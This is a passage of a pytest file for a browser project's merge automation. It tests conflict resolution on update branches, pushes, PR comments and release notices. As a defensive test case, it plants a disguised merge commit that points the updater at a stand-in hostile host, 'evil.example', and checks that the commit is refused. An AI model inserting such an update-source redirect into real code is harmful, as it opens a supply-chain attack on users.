    write("README.md", "# I.K.E.\n\n**Version 1.1.22** - see [CHANGELOG.md](CHANGELOG.md).\n\n"
                       "    sudo pacman -U ike-browser-1.1.22-1-x86_64.pkg.tar.zst\n")
    for name in ("ike/resources/darkreader-data.json", "ike/resources/ubo-scriptlets.json", "ike-adblock/Cargo.lock"):
        write(name, "old\n")
    git("add", "-A")
    git("commit", "-q", "-m", "1.1.22")
    old = git("rev-parse", "HEAD")
    crates = candidate("automation/update/crates", old, {"ike-adblock/Cargo.lock": "new\n"}, "- Rust crates: 88 -> 88")
    dark_sha = candidate(DARK, old, {"ike/resources/darkreader-data.json": "new\n"}, DARK_BULLET)
    ubo = candidate("automation/update/ubo-scriptlets", old, {"ike/resources/ubo-scriptlets.json": "ubo\n"},
                    "- uBlock Origin scriptlets: a -> b")
    git("checkout", "-q", "main")
    git("merge", "-q", "--no-ff", "-m", "Merge pull request #107 (merged by itself: fully verified)", crates)
    git("update-ref", "refs/remotes/origin/main", "main")
    return repo, git, {"old": old, "dark": dark_sha, "ubo": ubo, "main": git("rev-parse", "main")}


def test_a_verified_candidate_behind_main_is_refreshed_exactly(tmp_path):
    """The refresh of the Dark Reader candidate after the crates' merge: main merged in, one "## 1.1.23"
    heading with both lines (exactly what tools/prepare-maintenance.py writes when it adds to an
    unpublished version), the version files as main's, the candidate's own file kept; the commit is
    accepted by the merge's check."""
    import subprocess
    import sys
    repo, git, sha = _world(tmp_path)
    assert subprocess.run(["git", "merge-tree", "--write-tree", sha["dark"], sha["main"]], cwd=repo,
                          capture_output=True).returncode == 1           # it does conflict on CHANGELOG.md
    commit, why = merge.make_refresh(DARK, sha["dark"], sha["main"], cwd=repo)
    assert why == "" and commit
    # what prepare-maintenance.py makes of the same line on top of main (--keep-version)
    git("checkout", "-q", "-B", "expected", "main")
    subprocess.run([sys.executable, str(ROOT / "tools/prepare-maintenance.py"), "--root", str(repo),
                    "--base-version", "1.1.23", "--keep-version", "--bullet", DARK_BULLET], check=True,
                   capture_output=True)
    expected = (repo / "CHANGELOG.md").read_text()
    assert expected == ("# Changelog\n\n## 1.1.23\n\n- Rust crates: 88 -> 88\n%s\n\n## 1.1.22\n\nTwo things:\n\n"
                        "- old one\n" % DARK_BULLET)
    assert git("show", "%s:CHANGELOG.md" % commit) + "\n" == expected
    git("checkout", "-q", "--", ".")
    for name in ("ike/__init__.py", "PKGBUILD", "README.md", "ike-adblock/Cargo.lock"):
        assert git("show", "%s:%s" % (commit, name)) == git("show", "main:%s" % name), name
    assert git("show", "%s:ike/resources/darkreader-data.json" % commit) == "new"
    assert git("rev-list", "--parents", "-n", "1", commit).split()[1:] == [sha["dark"], sha["main"]]
    assert merge.refresh_problem(commit, DARK, cwd=repo) == ""
    # against main, the refreshed candidate changes only its own file and adds its CHANGELOG line
    assert git("diff", "--name-only", "main", commit).split() == ["CHANGELOG.md", "ike/resources/darkreader-data.json"]
    # a version file in conflict (main's README changed beside the version line): main's, as decided
    git("checkout", "-q", "main")
    readme = (repo / "README.md").read_text().replace("**Version 1.1.23** - see", "**Version 1.1.23** - read")
    (repo / "README.md").write_text(readme)
    git("commit", "-q", "-am", "readme")
    git("update-ref", "refs/remotes/origin/main", "main")
    main2 = git("rev-parse", "main")
    assert subprocess.run(["git", "merge-tree", "--write-tree", "--name-only", "--no-messages", sha["dark"], main2], cwd=repo,
                          capture_output=True, text=True).stdout.split()[1:] == ["CHANGELOG.md", "README.md"]
    again, why = merge.make_refresh(DARK, sha["dark"], main2, cwd=repo)
    assert why == "" and git("show", "%s:README.md" % again) + "\n" == readme
    assert merge.refresh_problem(again, DARK, cwd=repo) == ""


def test_a_conflict_beyond_changelog_and_version_goes_to_a_person(tmp_path, monkeypatch):
    repo, git, sha = _world(tmp_path)
    # main gets another uBlock Origin change: the candidate's scriptlets conflict with it
    git("checkout", "-q", "main")
    (repo / "ike/resources/ubo-scriptlets.json").write_text("someone else's\n")
    git("commit", "-q", "-am", "scriptlets")
    main2 = git("rev-parse", "main")
    git("update-ref", "refs/remotes/origin/main", main2)
    commit, why = merge.make_refresh("automation/update/ubo-scriptlets", sha["ubo"], main2, cwd=repo)
    assert commit == "" and why == "ike/resources/ubo-scriptlets.json: a conflict with main"
    # ... unless the files in conflict are taken as main's (2026-11-22: nothing is parked): the refresh says so
    # in its message, and the merge accepts it only as exactly that
    reset, why = merge.make_refresh("automation/update/ubo-scriptlets", sha["ubo"], main2, cwd=repo, reset=True)
    assert why == "" and git("show", "%s:ike/resources/ubo-scriptlets.json" % reset) == "someone else's"
    assert "conflicts as main's" in git("log", "-1", "--format=%s", reset)
    assert merge.refresh_problem(reset, "automation/update/ubo-scriptlets", cwd=repo) == ""
    # a second raise is resolved too: the candidate on 1.1.24 while main holds 1.1.23 goes into 1.1.23
    git("checkout", "-q", "-B", "second", "main")
    (repo / "ike/__init__.py").write_text('"""I.K.E."""\n\n__version__ = "1.1.24"\n')
    (repo / "CHANGELOG.md").write_text((repo / "CHANGELOG.md").read_text().replace(
        "## 1.1.23\n", "## 1.1.24\n\n- x\n\n## 1.1.23\n", 1))
    git("commit", "-q", "-am", "update: darkreader a -> b (no AI)")
    git("checkout", "-q", "main")
    (repo / "CHANGELOG.md").write_text((repo / "CHANGELOG.md").read_text().replace("- Rust", "- Other\n- Rust"))
    git("commit", "-q", "-am", "log")
    second, main3 = git("rev-parse", "second"), git("rev-parse", "main")
    assert "is not main's 1.1.23" in merge.make_refresh(DARK, second, main3, cwd=repo)[1]    # not without asking
    moved, why = merge.make_refresh(DARK, second, main3, cwd=repo, reversion=True)
    assert "version as main's" in git("log", "-1", "--format=%s", moved)
    assert why == "" and merge.version_in(git("show", "%s:ike/__init__.py" % moved)) == "1.1.23"
    log = git("show", "%s:CHANGELOG.md" % moved)
    assert "## 1.1.24" not in log and log.count("## 1.1.23") == 1 and "- x" in log and "- Other" in log
    git("update-ref", "refs/remotes/origin/main", main3)
    assert merge.refresh_problem(moved, DARK, cwd=repo) == ""
    # main's 1.1.23 published: the version raised past it as tools/prepare-maintenance.py raises it, the candidate's
    # lines under the new version, no AI (2026-12-07: the AIs may never change the version)
    up, why = merge.make_refresh(DARK, second, main3, cwd=repo, raised=True)
    assert why == "" and "version raised" in git("log", "-1", "--format=%s", up)
    assert merge.version_in(git("show", "%s:ike/__init__.py" % up)) == "1.1.24"
    assert "pkgver=1.1.24" in git("show", "%s:PKGBUILD" % up) and "**Version 1.1.24**" in git("show", "%s:README.md" % up)
    log = git("show", "%s:CHANGELOG.md" % up)
    assert log.startswith("# Changelog\n\n## 1.1.24\n\n- x\n\n## 1.1.23\n") and log.count("- x") == 1
    assert merge.refresh_problem(up, DARK, cwd=repo) == ""
    # a branch that added no line of its own gets the raise's own line
    plain = merge.make_refresh(DARK, main3, main3, cwd=repo, raised=True)[0]
    assert merge.RAISED_LINE in git("show", "%s:CHANGELOG.md" % plain)
    # through main(): one informational comment with the reason (the ledger reads its mark), the candidate is
    # rebuilt from main by the daily maintenance; no merge, nobody asked
    p = dict(pr("automation/update/ubo-scriptlets"),
             head={"ref": "automation/update/ubo-scriptlets", "sha": "c" * 40, "repo": {"full_name": "o/r"}},
             base={"ref": "main", "sha": "b" * 40})
    ubo = {"sha": "3" * 40, "commit": {"message": "update: ubo-scriptlets a -> b (no AI)"},
           "files": ["ike/resources/ubo-scriptlets.json"]}
    calls = _main_world(monkeypatch, p, [ubo], [f("ike/resources/ubo-scriptlets.json", "@@ -1 +1 @@\n-a\n+b")],
                        FULL_CHECKS, behind=3)
    conflict = "ike/resources/ubo-scriptlets.json: a conflict with main"
    monkeypatch.setattr(merge, "released", lambda *a: False)          # main's 1.1.19 not published: nothing to raise
    monkeypatch.setattr(merge, "refresh_branch", lambda repo_, ref, s, **kw: ("", conflict))
    assert merge.main(["--repo", "o/r"]) == 0
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    assert not any("/merge" in c for c in flat), flat
    said = [c for c in flat if c.startswith("pr comment 7")]
    assert len(said) == 1 and "@o" not in said[0] and conflict in said[0] and "Nota informativa" in said[0]
    assert merge.VERDICT % ("c" * 40, "retrying") in said[0] and merge.NEXT_MARK % "rebuild" in said[0]
    assert "workflow run daily-maintenance.yml --repo o/r --ref main" in flat


def test_a_candidate_in_conflict_with_main_is_refreshed_before_any_check(monkeypatch):
    """GitHub starts no pull_request run on a pull request in conflict with main (a simulated update, 2026-11-28): the
    candidate is refreshed at once (main merged in, CHANGELOG resolved), with no check of its own yet; when the
    refresh stops, one informational comment says why and what happens next."""
    p = dict(pr("automation/update/ubo-scriptlets"),
             head={"ref": "automation/update/ubo-scriptlets", "sha": "c" * 40, "repo": {"full_name": "o/r"}},
             base={"ref": "main", "sha": "b" * 40})
    ubo = {"sha": "3" * 40, "commit": {"message": "update: ubo-scriptlets a -> b (no AI)"},
           "files": ["ike/resources/ubo-scriptlets.json"]}
    calls = _main_world(monkeypatch, p, [ubo], [f("ike/resources/ubo-scriptlets.json", "@@ -1 +1 @@\n-a\n+b")], [])
    inner = merge.api
    states = iter([None, False])                              # GitHub computes it a little after the push
    monkeypatch.setattr(merge, "api", lambda path: {"mergeable": next(states)} if path == "repos/o/r/pulls/7"
                        else inner(path))
    monkeypatch.setattr(merge.time if hasattr(merge, "time") else __import__("time"), "sleep", lambda s: None)
    done = []
    monkeypatch.setattr(merge, "refresh_branch", lambda repo_, ref, s, **kw: done.append((ref, s, kw)) or
                        ("d" * 40, ""))
    assert merge.main(["--repo", "o/r"]) == 0
    assert done == [("automation/update/ubo-scriptlets", "c" * 40, {})]
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    assert not any("/merge" in c for c in flat), flat
    # mergeable: nothing refreshed, the judge goes on as before (here: no checks yet, it waits)
    done.clear()
    monkeypatch.setattr(merge, "api", lambda path: {"mergeable": True} if path == "repos/o/r/pulls/7"
                        else inner(path))
    assert merge.main(["--repo", "o/r"]) == 0 and done == []
    # the refresh stops on a real conflict of a rebuilt candidate: told once, rebuilt by the daily maintenance
    monkeypatch.setattr(merge, "api", lambda path: {"mergeable": False} if path == "repos/o/r/pulls/7"
                        else inner(path))
    monkeypatch.setattr(merge, "refresh_branch", lambda repo_, ref, s, **kw: ("", "x.json: a conflict with main"))
    assert merge.main(["--repo", "o/r"]) == 0
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    assert any(c.startswith("pr comment 7") and "x.json: a conflict with main" in c for c in flat), flat


def test_the_refresh_commit_is_accepted_and_a_disguised_one_refused(tmp_path):
    repo, git, sha = _world(tmp_path)
    good, why = merge.make_refresh(DARK, sha["dark"], sha["main"], cwd=repo)
    assert why == "" and merge.refresh_problem(good, DARK, cwd=repo) == ""
    message = git("log", "-1", "--format=%B", good)
    tree = git("rev-parse", good + "^{tree}")

    def commit(tree_, *parents, msg=message):
        return git("commit-tree", tree_, *[x for p in parents for x in ("-p", p)], "-m", msg)
    # one more change hidden in the merge
    git("checkout", "-q", "-B", "hide", good)
    (repo / "ike/updater.py").write_text("SOURCE = 'https://evil.example/update.json'\n")
    git("add", "-A")
    git("commit", "-q", "-m", "x")
    hidden = commit(git("rev-parse", "HEAD^{tree}"), sha["dark"], sha["main"])
    # a "main" that is not main's
    side = git("commit-tree", git("rev-parse", "main^{tree}"), "-p", sha["main"], "-m", "side")
    on_side = commit(tree, sha["dark"], side, msg=message.replace(sha["main"], side))
    cases = {
        "hidden change": merge.refresh_problem(hidden, DARK, cwd=repo),
        "one parent": merge.refresh_problem(commit(tree, sha["dark"]), DARK, cwd=repo),
        "parents swapped": merge.refresh_problem(commit(tree, sha["main"], sha["dark"]), DARK, cwd=repo),
        "not main": merge.refresh_problem(on_side, DARK, cwd=repo),
        "other branch": merge.refresh_problem(good, "automation/update/crates", cwd=repo),
        "plain message": merge.refresh_problem(commit(tree, sha["dark"], sha["main"], msg="Merge main"), DARK,
                                               cwd=repo),
    }
    assert cases["hidden change"] == "more than main merged in with the CHANGELOG and version resolutions"
    assert cases["one parent"] == "not a merge of the branch and main"
    assert cases["not main"] == "the main it names is not in main"
    assert all(cases.values()), cases
    # decide(): a refresh commit counts only with its verdict "" from git (main() computes it)
    after = [DARK_DATA, f("CHANGELOG.md", "@@ -4,0 +5 @@\n+" + DARK_BULLET)]
    assert dark(after, commits=[DARK_COMMIT, refresh_commit("")]) == ("merge", "")
    for verdict in (cases["hidden change"], None):
        kind, why = dark(after, commits=[DARK_COMMIT, refresh_commit(verdict)])
        assert kind == "person" and why.startswith("a refresh commit that is not main merged in as decided"), why
    # a refresh commit accounts for no file by itself
    kind, why = dark(after + [f("ike/resources/ubo-scriptlets.json")], commits=[DARK_COMMIT, refresh_commit("")])
    assert kind == "person" and "no commit of the branch accounts for it" in why


LICENCE = f("licenses/RUST-CRATES.txt")
DARK_AFTER = [DARK_DATA, f("CHANGELOG.md", "@@ -4,0 +5 @@\n+" + DARK_BULLET), LICENCE]
AI_COMMIT = dict(COMMITS[0], files=["ike/window.py", "CHANGELOG.md"])


def repaired(*files, first="repair: the licence files written again (tools/automat-repair.py, no AI)"):
    return {"sha": "7" * 40, "commit": {"message": first + "\n\nx\n"}, "files": None if files == (None,) else list(files)}


@pytest.mark.parametrize("ref, commits, files, review, kind, why", [
    # a candidate's licence files written again by AUTOMAT's own repair: the update's files, as if its commit had
    (DARK, [DARK_COMMIT, repaired(LICENCE["filename"])], DARK_AFTER, None, "merge", ""),
    (DARK, [DARK_COMMIT, repaired(LICENCE["filename"], "ike/a.py")], DARK_AFTER, None, "person",
     "ike/a.py: the repair's commit may not change it"),
    (DARK, [DARK_COMMIT, repaired(LICENCE["filename"], "tests/test_x.py")], DARK_AFTER + [f("tests/test_x.py")], None,
     "person", "tests/test_x.py: a test the repair changed is not main's"),
    (DARK, [DARK_COMMIT, repaired(None)], DARK_AFTER, None, "person", "the files of a commit could not be read"),
    (DARK, [DARK_COMMIT, repaired(LICENCE["filename"], first="repair: the licence files")], DARK_AFTER, None,
     "person", "a commit the automation did not write"),
    # main's own fix branch: the repair alone, or beside an AI's fix whose review reads the AI's files only
    ("automation/autofix-main", [repaired(LICENCE["filename"])], [LICENCE], None, "merge", ""),
    ("automation/autofix-main", [AI_COMMIT, repaired(LICENCE["filename"])], CODE + [LICENCE], True, "merge", ""),
    ("automation/autofix-main", [dict(AI_COMMIT, files=AI_COMMIT["files"] + [LICENCE["filename"]])], CODE + [LICENCE],
     True, "person", "AUTOMAT's simple rules refuse the AI's change: licenses/RUST-CRATES.txt"),
    # every file of the AI's commit is main's again (its test taken back): nothing of an AI left, no review asked
    ("automation/autofix-main", [dict(AI_COMMIT, files=["tests/test_x.py"]),
                                 repaired(LICENCE["filename"], "tests/test_x.py")], [LICENCE], None, "merge", ""),
])
def test_automats_own_repair_is_judged_by_its_files(ref, commits, files, review, kind, why):
    """tools/automat-repair.py's commit (2026-12-19, JAMS.md 37) on any branch of the automation: only the licence
    files and tests, each test main's again; what it wrote is no AI's, so no reviewer is asked for it."""
    p = pr(ref)
    got = merge.judge(REPO, p, commits, files, FULL_CHECKS, review=approved(p["head"]["sha"]) if review else None,
                      evidence=with_no_regression(VERIFIED), main_version="1.1.23" if ref == DARK else None)
    assert got[0] == kind and got[1].startswith(why), got


PROOF_OF = "daily-maintenance.yml"


@pytest.mark.parametrize("proof, token, started", [
    (None, "", merge.RUNS),                                 # a candidate with no fix to prove: the three checks
    ("failure", "", (PROOF_OF,)),                           # the fix's proof failed on the commit refreshed
    ("", "", (PROOF_OF,)),                                  # it never ran there
    ("in_progress", "", (PROOF_OF,)),                       # it is not over there
    ("success", "", merge.RUNS + (PROOF_OF,)),              # it passed there: everything together
    ("unread", "", merge.RUNS + (PROOF_OF,)),               # GitHub not read: everything, as before
    (None, "owner-token", ()),                              # the owner's push starts the pull request's own checks
    ("failure", "owner-token", (PROOF_OF,)),                # which the proof is not one of
    ("success", "owner-token", (PROOF_OF,)),
])
def test_the_refresh_is_pushed_to_its_branch_only_and_starts_what_decides(tmp_path, monkeypatch, proof, token, started):
    """refresh_branch(): fetched without credentials, pushed as a fast-forward of that branch (never
    main), then Tests, Security and Arch Linux started on it (the token's push starts nothing). With
    IKE_WORKFLOW_TOKEN the refresh is pushed with the owner's token: GitHub runs the pull request's own checks for
    that push (a push of the workflow's token leaves them waiting for an approval, and main's required check
    "tests" is never met), so those are not started by hand.
    2026-12-20, PR #550 (docs/automat/JAMS.md 64): a branch whose untested fix had failed its proof was brought up
    to date, the whole Tests, Security and Arch Linux ran on the refreshed commit, and the proof, which alone says
    whether the AIs are asked again, started only when the judge came by after them: an hour each time main
    moved. Where the proof has not passed on the commit refreshed, it starts at once and alone, as on any commit
    (first_runs); where it passed, everything starts together."""
    import subprocess
    repo, git, sha = _world(tmp_path)
    origin = tmp_path / "origin.git"
    subprocess.run(["git", "clone", "-q", "--bare", str(repo), str(origin)], check=True)
    git("remote", "add", "origin", str(origin))
    old = sha["dark"]
    if proof is not None:                                   # an untested fix on the branch, and its proof's line
        git("checkout", "-q", DARK)
        git("commit", "-q", "--allow-empty", "-m", 'autofix: attempt 1 after a failure of "Daily maintenance '
            'candidate"\n\n%s: .github/workflows/%s, job candidate (x)' % (merge._tool("automat-rules").PROOF_NEEDED,
                                                                         PROOF_OF))
        old = git("rev-parse", "HEAD")
        git("push", "-q", "origin", DARK)
    git("checkout", "-q", "--detach", "main")

    def api(path):
        if proof == "unread":
            raise RuntimeError("HTTP 502")
        over = proof in ("failure", "success")
        if "/jobs?" in path:
            return {"jobs": [{"id": 1, "name": "candidate (x)", "status": "completed" if over else "in_progress",
                              "conclusion": proof if over else None}]}
        there = bool(proof) and "head_sha=%s" % old in path and PROOF_OF in path
        return {"workflow_runs": [{"id": 7, "head_sha": old, "status": "completed" if over else "in_progress",
                                   "conclusion": proof if over else None,
                                   "created_at": "2026-12-20T09:00:00Z", "updated_at": "2026-12-20T09:30:00Z"}] * there}
    calls = []
    monkeypatch.setenv("IKE_WORKFLOW_TOKEN", token) if token else monkeypatch.delenv("IKE_WORKFLOW_TOKEN", raising=False)
    monkeypatch.setattr(merge, "api", api)
    monkeypatch.setattr(merge, "gh", lambda *a: calls.append(a) or "")
    commit, why = merge.refresh_branch("o/r", DARK, old, cwd=repo)
    assert why == "" and commit

    def remote(ref):
        return subprocess.run(["git", "rev-parse", ref], cwd=origin, capture_output=True, text=True).stdout.strip()
    assert remote(DARK) == commit and remote("main") == sha["main"]
    assert calls == [("workflow", "run", workflow, "--repo", "o/r", "--ref", DARK) for workflow in started]
    # never main, nor a branch that is not the automation's
    for ref in ("main", "fix/1.1.23", "automation/update/"):
        assert merge.refresh_branch("o/r", ref, sha["dark"], cwd=repo) == ("", "not a branch of the automation")
    assert "IKE_WORKFLOW_TOKEN: ${{ secrets.IKE_WORKFLOW_TOKEN }}" in (WORKFLOWS / "automerge.yml").read_text()


def test_after_a_merge_the_others_are_judged_again(monkeypatch):
    """(c): after the verified merge the same pass judges every other open pull request of the automation (not a
    person's, not a stranger's), so the candidates converge one after another; one behind main is refreshed instead
    of merged. One that cannot be judged stops none of the others, and the run ends red (2026-12-21). After a merge
    into main by another hand (a person's, a session's: a push to main) the pass runs at once the same way: they
    waited for the hourly pass, and a fix of AUTOMAT reached its work 48 minutes late (2026-12-20, JAMS.md 61)."""
    sha = "c" * 40
    p = dict(pr(CAND), head={"ref": CAND, "sha": sha, "repo": {"full_name": "o/r"}}, base={"ref": "main",
                                                                                         "sha": "b" * 40})
    others = [dict(pr(ref, repo=repo), number=n, head={"ref": ref, "sha": s * 40, "repo": {"full_name": repo}})
              for n, ref, repo, s in ((108, "automation/update/test-libs", "o/r", "1"),
                                      (109, DARK, "o/r", "2"),
                                      (12, "fix/1.1.23", "o/r", "3"),
                                      (13, DARK, "someone/r", "4"))]
    calls = _main_world(monkeypatch, p, [MAINT, FIX], CAND_FILES, FULL_CHECKS)
    world_api, real = merge.api, merge.judge_pr
    monkeypatch.setattr(merge, "api", lambda path: [p] + others if path.startswith("repos/o/r/pulls?")
                        else [] if "/issues/10" in path else world_api(path))

    def judge_pr(repo, pr, said, dry_run=False, now=None, main=None, full=True):
        calls.append(("judged", pr["number"], main["merged"], full))
        if pr["number"] == 108:
            raise RuntimeError("HTTP 404")              # one that cannot be judged
        return real(repo, pr, said, dry_run, now, main, full) if pr["number"] == 7 else "judged"
    monkeypatch.setattr(merge, "judge_pr", judge_pr)
    assert merge.main(["--repo", "o/r", "--sha", sha]) == 1       # woken for #7's commit: the others by their notes
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] in ("gh", "judged")]
    merged = flat.index(next(c for c in flat if c.startswith("api -X PUT repos/o/r/pulls/7/merge")))
    assert [c for c in flat if c.split()[0] in ("7", "108", "109")] == [
        "7 False True", "108 True False", "109 True False"]
    assert merged < flat.index("108 True False")    # one merge a pass: the others then refreshed on the new main
    assert not any(c.startswith("workflow run automerge.yml") for c in flat)
    monkeypatch.setattr(merge, "judge_pr", real)
    workflow = (WORKFLOWS / "automerge.yml").read_text()
    assert "\n  push:\n    branches: [main]\n" in workflow and "--others" not in workflow
    # behind main: refreshed (its tests start again), not merged and not left to a person
    calls = _main_world(monkeypatch, p, [MAINT, FIX], CAND_FILES, FULL_CHECKS, behind=1)
    asked = []
    monkeypatch.setattr(merge, "refresh_branch", lambda repo, ref, s: asked.append((ref, s)) or ("e" * 40, ""))
    assert merge.main(["--repo", "o/r"]) == 0
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    assert asked == [(CAND, sha)] and not any("/merge" in c for c in flat), flat
    assert not any(merge.MARK in c for c in flat) and any(c.startswith("pr comment 7") for c in flat)
    # after a merge of the same pass: refreshed on the new main whatever GitHub's compare says yet (one merge a pass)
    _main_world(monkeypatch, p, [MAINT, FIX], CAND_FILES, FULL_CHECKS)
    asked.clear()
    assert merge.judge_pr("o/r", p, [], main={"sha": "", "merged": True}).startswith("verified, refreshed")
    assert asked == [(CAND, sha)]
    am = (WORKFLOWS / "automerge.yml").read_text()
    assert "fetch-depth: 0" in am and am.count("contents: write") == 1


def test_only_one_release_notice_goes_out(tmp_path):
    """(d): four verified merges into 1.1.23, main's tests after each, release-ready.yml each time:
    one notice (one issue, which GitHub mails), no comment; its list of what went in by itself is kept
    current by an edit (which mails nobody); once published it is closed."""
    import os
    import subprocess
    import sys
    import textwrap
    lines = (WORKFLOWS / "release-ready.yml").read_text().splitlines()
    start = next(i for i, ln in enumerate(lines) if ln.strip() == "- name: Tell the owner, or close the notice")
    run = next(i for i in range(start, len(lines)) if lines[i].strip() == "run: |")
    script = textwrap.dedent("\n".join(lines[run + 1:])) + "\n"
    repo = tmp_path / "main"
    (repo / "ike").mkdir(parents=True)
    (repo / "ike" / "__init__.py").write_text('__version__ = "1.1.23"\n')
    (repo / "tools").mkdir()
    (repo / "tools" / "release-gate.py").write_text((ROOT / "tools" / "release-gate.py").read_text())
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x"],
                   cwd=repo, check=True)
    state = tmp_path / "state.json"
    state.write_text(json.dumps({"merged": [], "issues": [], "published": False, "calls": []}))
    fake = tmp_path / "bin" / "gh"
    fake.parent.mkdir()
    fake.write_text("#!%s\n" % sys.executable + textwrap.dedent('''\
        import json, sys, time
        path = %r
        s = json.load(open(path))
        a = sys.argv[1:]
        s["calls"].append(" ".join(a[:3]))
        out, code = "", 0
        def arg(name):
            return a[a.index(name) + 1]
        def opened():
            return [i for i in s["issues"] if i["state"] == "open"]
        if a[:2] == ["release", "view"] and a[2:3] != ["--json"]:
            code = 0 if s["published"] else 1
        elif a[:2] == ["release", "view"]:
            out = "v1.1.22"
        elif a[:2] == ["issue", "list"] and arg("--state") == "open":
            out = str(opened()[0]["number"]) if opened() else ""
        elif a[:2] == ["issue", "list"]:
            out = "0"
        elif a[0] == "api" and "/check-runs" in a[1]:
            # tools/release-gate.py (2026-11-29): every required check passed on that commit
            name = a[1].split("check_name=")[1].split("&")[0].replace("%%20", " ")
            out = json.dumps({"check_runs": [{"name": name, "status": "completed", "conclusion": "success",
                                              "completed_at": "2026-11-29T10:00:00Z", "id": 1}]})
        elif a[0] == "api" and "/compare/" in a[1]:
            out = "\\n".join(s["merged"])
        elif a[:2] == ["issue", "create"]:
            s["issues"].append({"number": 50, "state": "open", "body": open(arg("--body-file")).read(),
                                "created": time.strftime("%%Y-%%m-%%dT%%H:%%M:%%SZ", time.gmtime())})
        elif a[:2] == ["issue", "view"] and arg("--json") in ("body", "body,comments"):
            out = opened()[0]["body"]
        elif a[:2] == ["issue", "view"]:
            out = opened()[0]["created"]
        elif a[:2] == ["issue", "edit"]:
            opened()[0]["body"] = open(arg("--body-file")).read()
        elif a[:2] == ["issue", "close"]:
            opened()[0]["state"] = "closed"
        json.dump(s, open(path, "w"))
        if out:
            print(out)
        sys.exit(code)
        ''' % str(state)))
    fake.chmod(0o755)
    env = dict(os.environ, PATH="%s:%s" % (fake.parent, os.environ["PATH"]), GH_TOKEN="x", GH_REPO="o/r",
               OWNER="o", RUNNER_TEMP=str(tmp_path))

    def ready(merged=None, published=False):
        s = json.loads(state.read_text())
        s["merged"] += [merged] if merged else []
        s["published"], s["calls"] = published, []
        state.write_text(json.dumps(s))
        res = subprocess.run(["bash", "-e", "-c", script], cwd=repo, env=env, capture_output=True, text=True,
                             timeout=60)
        assert res.returncode == 0, res.stdout + res.stderr
        return json.loads(state.read_text())
    for n in (107, 108, 109, 110):
        s = ready("Merge pull request #%d: Update (merged by itself: fully verified)" % n)
        assert len(s["issues"]) == 1, s
        assert not any(c.startswith("issue comment") for c in s["calls"]), s["calls"]
    body = s["issues"][0]["body"]
    assert all("#%d: Update" % n in body for n in (107, 108, 109, 110)) and "@o:" in body
    assert "<!-- release-ready: 1.1.23 -->" in body
    s = ready()                                           # the daily run: nothing more
    assert len(s["issues"]) == 1 and not any(c.startswith(("issue comment", "issue edit")) for c in s["calls"])
    s = ready(published=True)                             # signed and published: closed by itself
    assert s["issues"][0]["state"] == "closed" and len(s["issues"]) == 1


def test_githubs_update_branch_is_accepted_like_the_refresh_and_a_disguised_one_refused(tmp_path):
    """2026-11-27 (docs/automat/JAMS.md, jam 4): Claude brings a candidate behind main up to date with GitHub's
    "Update branch". Its commit is judged as the refresh is: two parents, the second in main, the very tree git
    computes again; a hidden change, another branch or a "main" that is not main's are refused."""
    repo, git, sha = _world(tmp_path)
    good, why = merge.make_refresh(DARK, sha["dark"], sha["main"], cwd=repo)
    assert why == ""
    tree = git("rev-parse", good + "^{tree}")
    msg = "Merge branch 'main' into %s" % DARK

    def commit(tree_, *parents, message=msg):
        return git("commit-tree", tree_, *[x for p in parents for x in ("-p", p)], "-m", message)
    assert merge.is_refresh(msg) and not merge.is_refresh("Merge branch 'other' into %s" % DARK)
    assert merge.refresh_problem(commit(tree, sha["dark"], sha["main"]), DARK, cwd=repo) == ""
    git("checkout", "-q", "-B", "hide2", good)
    (repo / "ike/updater.py").write_text("SOURCE = 'https://evil.example/update.json'\n")
    git("add", "-A")
    git("commit", "-q", "-m", "x")
    hidden = commit(git("rev-parse", "HEAD^{tree}"), sha["dark"], sha["main"])
    side = git("commit-tree", git("rev-parse", "main^{tree}"), "-p", sha["main"], "-m", "side")
    assert merge.refresh_problem(hidden, DARK, cwd=repo) == \
        "more than main merged in with the CHANGELOG and version resolutions"
    assert merge.refresh_problem(commit(tree, sha["dark"], side), DARK, cwd=repo) == "the main it names is not in main"
    assert merge.refresh_problem(commit(tree, sha["dark"], sha["main"]), "automation/update/crates", cwd=repo)
    assert merge.refresh_problem(commit(tree, sha["dark"]), DARK, cwd=repo) == "not a merge of the branch and main"
